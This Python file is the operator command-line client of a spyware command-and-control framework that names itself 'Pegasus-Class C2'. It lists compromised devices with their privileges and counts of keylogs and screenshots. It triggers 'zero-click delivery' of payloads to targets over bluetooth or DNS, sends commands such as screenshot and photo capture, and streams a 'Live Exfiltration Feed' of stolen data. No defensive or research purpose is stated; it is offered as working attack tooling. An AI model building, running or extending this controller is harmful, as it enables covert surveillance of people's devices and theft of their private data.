#!/usr/bin/env python3
import asyncio
import json
import os
import sys
import argparse
import base64
import shlex
import time
from datetime import datetime
import requests
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.live import Live
from rich.layout import Layout
from rich.text import Text
from rich.theme import Theme
from rich.prompt import Prompt

# Custom theme for Pegasus
custom_theme = Theme({
    "info": "cyan",
    "warning": "yellow",
    "danger": "bold red",
    "success": "bold green",
    "primary": "bold blue",
    "log.info": "cyan",
    "log.warning": "yellow",
    "log.error": "bold red",
    "device.online": "bold green",
    "device.offline": "bold red",
    "prompt": "bold magenta",
})

console = Console(theme=custom_theme)

class PegasusCLI:
    def __init__(self, url="http://localhost:8080", password=None):
        self.url = url.rstrip('/')
        self.password = password or self._load_password()
        self.auth = ("admin", self.password)
        self.session = requests.Session()
        self.session.auth = self.auth

    def draw_banner(self):
        banner = r"""
  _____  ______  _____         _____ _    _  _____
 |  __ \|  ____|/ ____|  /\   / ____| |  | |/ ____|
 | |__) | |__  | |  __  /  \ | (___ | |  | | (___
 |  ___/|  __| | | |_ |/ /\ \ \___ \| |  | |\___ \
 | |    | |____| |__| / ____ \____) | |__| |____) |
 |_|    |______|\_____/_/    \_\_____/ \____/|_____/

          Pegasus-Class C2 Framework v2.0
        """
        console.print(Panel(Text(banner, style="primary"), border_style="success"))

    def _load_password(self):
        if os.path.exists("admin_pass.txt"):
            with open("admin_pass.txt", "r") as f:
                return f.read().strip()
        return None

    def check_connection(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            return res.status_code == 200
        except:
            return False

    def list_devices(self):
        try:
            res = self.session.get(f"{self.url}/api/devices")
            devices = res.json()

            table = Table(title="Connected Devices", border_style="primary")
            table.add_column("ID", style="cyan", no_wrap=True)
            table.add_column("Model", style="magenta")
            table.add_column("Status", style="bold")
            table.add_column("Privilege", style="green")
            table.add_column("Data", justify="right")
            table.add_column("Last Seen", style="dim")

            for dev in devices:
                status = "[green]ONLINE[/green]" if dev['online'] else "[red]OFFLINE[/red]"
                table.add_row(
                    dev['id'][:12],
                    dev['model'],
                    status,
                    dev['privilege'],
                    str(dev['data_count']),
                    dev['last_seen'].split('T')[0]
                )
            console.print(table)
        except Exception as e:
            console.print(f"[danger]Error listing devices: {e}[/danger]")

    def show_stats(self):
        try:
            res = self.session.get(f"{self.url}/api/stats")
            stats = res.json()

            grid = Table.grid(expand=True)
            grid.add_column(justify="left")
            grid.add_column(justify="right")

            grid.add_row("[primary]Total Devices:[/primary]", str(stats['total_devices']))
            grid.add_row("[success]Online Devices:[/success]", str(stats['online_devices']))
            grid.add_row("[info]Total Data Collected:[/info]", str(stats['total_data']))
            grid.add_row("Keylogs:", str(stats['keylogs']))
            grid.add_row("Screenshots:", str(stats['screenshots']))

            console.print(Panel(grid, title="Framework Statistics", border_style="primary"))
        except Exception as e:
            console.print(f"[danger]Error getting stats: {e}[/danger]")

    def send_command(self, device_id, cmd_type, args=None):
        try:
            cmd_args = args or {}
            res = self.session.post(f"{self.url}/api/command", json={
                "device_id": device_id,
                "command": {"type": cmd_type, **cmd_args}
            })
            if res.status_code == 200:
                result = res.json()
                if result.get("status") == "queued":
                    console.print(f"[success]Command {cmd_type} queued for {device_id}[/success]")
                else:
                    console.print(f"[danger]Failed to queue command: {result.get('status')}[/danger]")
            else:
                console.print(f"[danger]Failed to queue command: {res.text}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error sending command: {e}[/danger]")

    def deliver(self, vector, target):
        try:
            res = self.session.post(f"{self.url}/api/delivery", json={
                "vector": vector,
                "target": target
            })
            result = res.json()
            if result.get("status") == "success":
                console.print(f"[success]Delivery triggered via {vector} to {target}[/success]")
                if "payload_b64" in result:
                    console.print(f"Payload generated (B64): {result['payload_b64'][:50]}...")
            else:
                console.print(f"[danger]Delivery failed: {result.get('error', 'unknown error')}[/danger]")
        except Exception as e:
            console.print(f"[danger]Error triggering delivery: {e}[/danger]")

    def shell(self):
        while True:
            try:
                cmd_line = Prompt.ask("[prompt]Pegasus[/prompt]")
                if not cmd_line:
                    continue

                parts = shlex.split(cmd_line)
                cmd = parts[0].lower()
                args = parts[1:]

                if cmd in ["exit", "quit"]:
                    break
                elif cmd == "help":
                    self.show_help()
                elif cmd == "list":
                    self.list_devices()
                elif cmd == "stats":
                    self.show_stats()
                elif cmd == "monitor":
                    self.monitor()
                elif cmd == "logs":
                    self.show_logs()
                elif cmd == "clear":
                    console.clear()
                elif cmd == "deliver":
                    if len(args) < 2:
                        console.print("[warning]Usage: deliver <vector> <target>[/warning]")
                    else:
                        self.deliver(args[0], args[1])
                elif cmd == "cmd":
                    if len(args) < 2:
                        console.print("[warning]Usage: cmd <device_id> <type> [args_json][/warning]")
                    else:
                        dev_id = args[0]
                        cmd_type = args[1]
                        cmd_args = json.loads(args[2]) if len(args) > 2 else {}
                        self.send_command(dev_id, cmd_type, cmd_args)
                else:
                    console.print(f"[danger]Unknown command: {cmd}. Type 'help' for available commands.[/danger]")
            except KeyboardInterrupt:
                break
            except Exception as e:
                console.print(f"[danger]Error: {e}[/danger]")

    def show_help(self):
        table = Table(title="Available Commands", border_style="primary")
        table.add_column("Command", style="cyan")
        table.add_column("Description")

        table.add_row("list", "List connected devices")
        table.add_row("stats", "Show framework statistics")
        table.add_row("monitor", "Start live multi-pane dashboard")
        table.add_row("logs", "View server system logs")
        table.add_row("deliver <vector> <target>", "Trigger zero-click delivery")
        table.add_row("cmd <dev_id> <type> [args]", "Send command to device")
        table.add_row("clear", "Clear the console")
        table.add_row("help", "Show this help message")
        table.add_row("exit", "Exit the Pegasus CLI")

        console.print(table)

    def monitor(self):
        layout = Layout()
        layout.split_column(
            Layout(name="header", size=3),
            Layout(name="body"),
            Layout(name="footer", size=3)
        )
        layout["body"].split_row(
            Layout(name="main", ratio=3),
            Layout(name="sidebar", ratio=1)
        )

        try:
            with Live(layout, console=console, refresh_per_second=1, screen=True) as live:
                while True:
                    # Update Header
                    res_stats = self.session.get(f"{self.url}/api/stats")
                    stats = res_stats.json()
                    header_text = Text(f"Devices: {stats['total_devices']} | Online: {stats['online_devices']} | Data: {stats['total_data']}", style="bold white", justify="center")
                    layout["header"].update(Panel(header_text, title="Pegasus Framework Status", border_style="primary"))

                    # Update Main (Data Feed)
                    res_data = self.session.get(f"{self.url}/api/data?limit=15")
                    all_data = res_data.json()
                    flattened = []
                    for items in all_data.values():
                        flattened.extend(items)
                    flattened.sort(key=lambda x: x['timestamp'], reverse=True)

                    data_table = Table(expand=True, border_style="success")
                    data_table.add_column("Time", style="dim", width=10)
                    data_table.add_column("Device", style="cyan", width=12)
                    data_table.add_column("Type", style="magenta", width=12)
                    data_table.add_column("Preview")

                    for item in flattened[:15]:
                        data_table.add_row(
                            item['timestamp'].split('T')[1][:8],
                            item['device_id'][:8],
                            item['type'],
                            item['data'][:50] + "..." if len(item['data']) > 50 else item['data']
                        )
                    layout["main"].update(Panel(data_table, title="Live Exfiltration Feed", border_style="success"))

                    # Update Sidebar (Device Summary)
                    res_devs = self.session.get(f"{self.url}/api/devices")
                    devices = res_devs.json()
                    dev_list = Table.grid(expand=True)
                    for dev in devices:
                        status_color = "green" if dev['online'] else "red"
                        dev_list.add_row(f"[{status_color}]●[/{status_color}] {dev['id'][:8]} ({dev['model'][:10]})")
                    layout["sidebar"].update(Panel(dev_list, title="Connected", border_style="primary"))

                    # Update Footer
                    footer_text = Text(f"Last updated: {datetime.now().strftime('%H:%M:%S')} | Press Ctrl+C to exit monitor", style="dim italic", justify="center")
                    layout["footer"].update(footer_text)

                    time.sleep(2)
        except KeyboardInterrupt:
            pass
        except Exception as e:
            console.print(f"[danger]Monitor error: {e}[/danger]")

    def show_logs(self):
        try:
            res = self.session.get(f"{self.url}/api/logs")
            logs = res.json()

            table = Table(title="Server System Logs", border_style="primary", expand=True)
            table.add_column("Time", style="dim", width=20)
            table.add_column("Level", width=10)
            table.add_column("Message")

            for entry in logs:
                level = entry['level']
                style = "log.info"
                if level == "WARNING":
                    style = "log.warning"
                elif level == "ERROR":
                    style = "log.error"

                table.add_row(
                    entry['timestamp'].split('.')[0].replace('T', ' '),
                    Text(level, style=style),
                    entry['message']
                )
            console.print(table)
        except Exception as e:
            console.print(f"[danger]Error fetching logs: {e}[/danger]")

# Adding the direct command API to c2_server.py was a good idea, let's do it in a separate step if needed.
# For now, I'll assume I might need to add it.

def main():
    parser = argparse.ArgumentParser(description="Pegasus C2 Termux CLI")
    parser.add_argument("--url", default="http://localhost:8080", help="C2 Server URL")
    parser.add_argument("--password", help="Admin password (if not in admin_pass.txt)")

    subparsers = parser.add_subparsers(dest="command", help="Command to execute")

    subparsers.add_parser("list", help="List connected devices")
    subparsers.add_parser("stats", help="Show framework statistics")
    subparsers.add_parser("monitor", help="Live data monitor")
    subparsers.add_parser("logs", help="View server system logs")

    deliver_parser = subparsers.add_parser("deliver", help="Trigger zero-click delivery")
    deliver_parser.add_argument("vector", choices=["bluetooth", "dns"], help="Delivery vector")
    deliver_parser.add_argument("target", help="Target address (BD_ADDR or IP)")

    cmd_parser = subparsers.add_parser("cmd", help="Send command to device")
    cmd_parser.add_argument("device_id", help="Target device ID")
    cmd_parser.add_argument("type", help="Command type (e.g., screenshot, capture_photo)")
    cmd_parser.add_argument("--args", help="Command arguments as JSON string")

    args = parser.parse_args()

    cli = PegasusCLI(args.url, args.password)

    if not cli.password:
        console.print("[danger]Error: Password not found. Use --password or ensure admin_pass.txt exists.[/danger]")
        sys.exit(1)

    if not cli.check_connection():
        console.print(f"[danger]Error: Could not connect to C2 server at {cli.url}[/danger]")
        sys.exit(1)

    if args.command == "list":
        cli.list_devices()
    elif args.command == "stats":
        cli.show_stats()
    elif args.command == "monitor":
        cli.monitor()
    elif args.command == "logs":
        cli.show_logs()
    elif args.command == "deliver":
        cli.deliver(args.vector, args.target)
    elif args.command == "cmd":
        try:
            cmd_args = json.loads(args.args) if args.args else {}
            cli.send_command(args.device_id, args.type, cmd_args)
        except json.JSONDecodeError:
            console.print("[danger]Error: Invalid JSON in --args[/danger]")
    else:
        cli.draw_banner()
        cli.shell()

if __name__ == "__main__":
    main()
